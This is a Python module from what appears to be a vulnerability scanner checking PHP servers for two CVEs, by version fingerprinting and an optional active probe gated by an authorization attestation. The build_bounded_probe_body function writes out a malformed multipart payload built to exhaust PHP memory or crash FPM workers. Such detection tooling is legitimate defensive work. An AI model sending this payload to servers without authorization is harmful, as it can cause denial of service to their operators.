from __future__ import annotations

from typing import Any, Dict, List, Optional

from .errors import AuthorizationError, RequestBudgetExceeded
from .evidence import EvidenceValidationEngine
from .http import HTTPClient, HTTPResult
from .knowledge import classify_php_version, get_vulnerability
from .models import CDNResult, Evidence, OriginAttribution, WAFResult
from .waf import WAFDetector

PROBE_REJECTED_STATUSES = {400, 403, 411, 413, 414, 417, 422, 429, 431}
NESTED_KEYS = 62
CONTROL_BODY = b"--x\nContent-Disposition: name=a; filename=\n\n"


def build_bounded_probe_body(size_mib: int = 1, parts: int = 120) -> bytes:

    size = max(1, min(int(size_mib), 8)) << 20
    name = b"a[]" + (b"[a]" * NESTED_KEYS)
    part = b"--\nContent-Disposition: name=" + name + b"; filename=\n\n"
    base = part * max(1, parts)
    if size < len(base):
        raise ValueError("probe size too small for requested parts")
    filler = (size - len(base)) // 3
    body = b"--\n" + (b"x:\n" * filler) + base[3:]
    return body[:-1]


def crash_signal(
    control: Optional[HTTPResult],
    probe: Optional[HTTPResult],
    sapi: Optional[str],
) -> Optional[str]:

    if probe is None:
        return None
    body = probe.body or b""
    if (
        b"Allowed memory size of " in body
        and b"bytes exhausted" in body
        and b"Unknown" in body
    ):
        return "php_memory_exhausted_unknown"
    control_ok = bool(control is not None and not control.error and control.status_code is not None)
    control_had_body = bool(control_ok and control.body)
    if probe.status_code == 500 and control_had_body and not body:
        return "differential_empty_500"
    if sapi and sapi.lower() in ("mod_php", "apache2handler"):
        return None
    if probe.status_code in (502, 503, 504):
        return "fpm_worker_failure"
    if probe.status_code == 200 and control_had_body and not body:
        return "differential_empty_200"
    return None


class PHPDetector:
    CVES = ("CVE-2026-109618", "CVE-2026-109619")

    def __init__(
        self,
        client: HTTPClient,
        engine: Optional[EvidenceValidationEngine] = None,
        timeout: float = 10,
    ):
        self.client = client
        self.engine = engine or EvidenceValidationEngine()
        self.timeout = timeout
        self.waf = WAFDetector()

    def detect(
        self,
        target_url: str,
        home: HTTPResult,
        php_fingerprint: Dict[str, Any],
        cdn: Optional[CDNResult] = None,
        waf: Optional[WAFResult] = None,
        origin: Optional[OriginAttribution] = None,
        active_probes: bool = False,
        authorized: bool = False,
        probe_size_mib: int = 1,
        force: bool = False,
    ) -> List[Evidence]:
        if active_probes and not authorized:
            raise AuthorizationError("active probes require an explicit authorization attestation")

        detected = bool(php_fingerprint.get("detected"))
        if not detected and not force:
            return []

        classifications = php_fingerprint.get("classification_by_cve") or {}

        probe_control: Optional[HTTPResult] = None
        probe_response: Optional[HTTPResult] = None
        probe_error = ""
        signature: Optional[str] = None
        probe_rejected: Optional[int] = None
        probe_blocked: Optional[WAFResult] = None
        active_detail = "not requested"
        active_requests = 0
        active_attempts = 0
        active_before = self.client.stats.attempts

        if active_probes and (detected or force):
            active_detail = "control request failed"
            probe_control = self.client.request(
                target_url,
                method="POST",
                headers={"Content-Type": "multipart/form-data; boundary=x"},
                body=CONTROL_BODY,
                retryable=False,
            )
            active_requests += 1
            if not probe_control.error and probe_control.status_code is not None and probe_control.status_code < 500:
                active_detail = "probe request completed"
                try:
                    body = build_bounded_probe_body(probe_size_mib)
                    probe_response = self.client.request(
                        target_url,
                        method="POST",
                        headers={"Content-Type": "multipart/form-data; boundary="},
                        body=body,
                        retryable=False,
                    )
                    active_requests += 1
                except RequestBudgetExceeded:
                    raise
                except (ValueError, TypeError, OSError) as exc:
                    probe_error = f"probe construction/transport failed: {exc}"
                if probe_response is not None:
                    if probe_response.error:
                        probe_error = probe_response.error
                        active_detail = f"probe request failed: {probe_response.error}"
                    elif probe_response.status_code in PROBE_REJECTED_STATUSES:
                        probe_rejected = probe_response.status_code
                        active_detail = f"probe rejected with HTTP {probe_rejected} before PHP parsed it"
                    else:
                        signature = crash_signal(probe_control, probe_response, php_fingerprint.get("sapi"))
                    probe_blocked = self.waf.assess_interference(probe_control, probe_response)
            else:
                probe_error = probe_control.error or "control response was not usable"
                active_detail = f"control request unusable: {probe_error}"
            active_attempts = self.client.stats.attempts - active_before

        evidences: List[Evidence] = []
        for cve in self.CVES:
            observed: List[str] = []
            expected: List[str] = []
            limitations: List[str] = []
            contradictions: List[str] = []
            blocked = False
            block_reason = ""
            classification = classifications.get(cve) or classify_php_version(
                php_fingerprint.get("version"),
                php_fingerprint.get("distro_marker"),
                cve,
            )
            version_state = {
                "VULNERABLE": "VULNERABLE",
                "EOL": "EOL",
                "PATCHED": "PATCHED",
                "NOT_AFFECTED": "NOT_AFFECTED",
                "UNKNOWN": "UNKNOWN",
            }.get(classification.get("status", "UNKNOWN"), "UNKNOWN")
            version_based = version_state in ("VULNERABLE", "EOL", "PATCHED", "NOT_AFFECTED")
            backport_risk = bool(classification.get("backport_risk"))

            if detected:
                observed.append(f"php_detected=true source={php_fingerprint.get('source')}")
                if php_fingerprint.get("version"):
                    observed.append(
                        f"php_version={php_fingerprint.get('version')} source={php_fingerprint.get('source')}"
                    )
                if php_fingerprint.get("server"):
                    observed.append(f"server={php_fingerprint.get('server')}")
                if php_fingerprint.get("sapi"):
                    observed.append(
                        f"sapi={php_fingerprint.get('sapi')} "
                        f"source={php_fingerprint.get('sapi_source') or 'unknown'} "
                        f"confidence={php_fingerprint.get('sapi_confidence') or 'UNKNOWN'} "
                        f"persistent_worker={php_fingerprint.get('persistent_worker')}"
                    )
                else:
                    observed.append(
                        "sapi=unknown persistent_worker=unknown (no explicit SAPI evidence)"
                    )
                if php_fingerprint.get("distro_marker"):
                    observed.append(f"distro_marker={php_fingerprint.get('distro_marker')}")
                expected.append("PHP version in the affected branch")
            else:
                observed.append("php_detected=false")

            if active_probes:
                observed.append(f"active_probe={active_detail}")
                if signature:
                    observed.append(f"crash_signature={signature}")
                    expected.append("vulnerability-specific differential from a successful control request")
                if probe_rejected:
                    expected.append("probe parsed by PHP (not rejected by the fronting server)")
                    limitations.append(
                        f"The probe was rejected with HTTP {probe_rejected}; the server did not parse it, so no conclusion is supported."
                    )
                if probe_error:
                    limitations.append(f"Active probe did not complete: {probe_error}")
                if signature:
                    limitations.append(
                        "A crash/empty 5xx can be caused by memory limits, load, proxies or restarts and is not proof of RCE."
                    )
                if probe_blocked and probe_blocked.blocked:
                    blocked = True
                    block_reason = probe_blocked.blocked_reason
                    limitations.append(
                        "The active probe was blocked by a security control; version suspicion remains unverified."
                    )

            if version_state == "NOT_AFFECTED":
                limitations.append(
                    f"The disclosed PHP version is outside the affected range for {cve}."
                )
            if version_based and version_state != "NOT_AFFECTED":
                limitations.append(
                    "Version evidence is suspicion only; no version banner proves exploitability."
                )
                if backport_risk:
                    limitations.append(
                        "Distribution package marker present: a vendor may have backported the fix without a version bump."
                    )
                if cve == "CVE-2026-109619" and php_fingerprint.get("persistent_worker") is not True:
                    limitations.append(
                        "CVE-2026-109619 is primarily relevant to persistent worker SAPIs; persistence was not established."
                    )

            contradictions_list = list(contradictions)
            if signature and version_state == "PATCHED":
                contradictions_list.append(
                    "A patched PHP version is advertised, but the probe produced a worker/memory differential."
                )

            ev = Evidence(
                vuln_id=cve,
                target=target_url,
                endpoint=target_url,
                detection_method=(
                    "passive_version_fingerprint"
                    + ("+bounded_active_probe" if active_probes else "")
                ),
                observed=observed,
                expected=expected,
                response_status=(probe_response.status_code if probe_response is not None else home.status_code),
                response_headers=(probe_response.headers if probe_response is not None else home.headers),
                cdn=cdn,
                waf=probe_blocked or waf,
                origin_attribution=origin,
                reproducibility="unknown",
                behavioral=bool(signature),
                version_based=version_based,
                version_state=version_state,
                version_value=php_fingerprint.get("version"),
                version_source=php_fingerprint.get("source"),
                blocked=blocked,
                block_reason=block_reason,
                control_ok=bool(
                    probe_control is not None
                    and not probe_control.error
                    and probe_control.status_code is not None
                    and probe_control.status_code < 500
                ),
                timeout=bool(
                    (probe_response is not None and probe_response.error_kind == "timeout")
                    or (home.error_kind == "timeout")
                ),
                dns_failure=bool(home.error_kind == "dns"),
                connection_error=bool(
                    (probe_response is not None and probe_response.error_kind == "connection")
                    or home.error_kind == "connection"
                ),
                test_completed=True,
                contradictions=contradictions_list,
                limitations=limitations,
                attack_path_type="inferred" if (version_based or signature) else "theoretical",
                extra={
                    "php_detected": detected,
                    "backport_risk": backport_risk,
                    "persistent_worker": php_fingerprint.get("persistent_worker"),
                    "sapi": php_fingerprint.get("sapi"),
                    "sapi_source": php_fingerprint.get("sapi_source"),
                    "sapi_confidence": php_fingerprint.get("sapi_confidence"),
                    "active_probe": active_probes,
                    "active_detail": active_detail,
                    "active_requests": active_requests,
                    "active_attempts": active_attempts,
                    "crash_signature": signature,
                    "probe_rejected_status": probe_rejected,
                    "probe_error": probe_error,
                    "probe_status": probe_response.status_code if probe_response is not None else None,
                    "probe_response_bytes": len(probe_response.body) if probe_response is not None else None,
                    "control_status": probe_control.status_code if probe_control is not None else None,
                    "probe_size_mib": probe_size_mib if active_probes else 0,
                    "generic_error_count": 1 if (probe_response is not None and probe_response.status_code in (500, 502, 503, 504)) else 0,
                    "knowledge": get_vulnerability(cve).to_dict(),
                },
                synthetic=False,
            )
            evidences.append(ev)
        return evidences
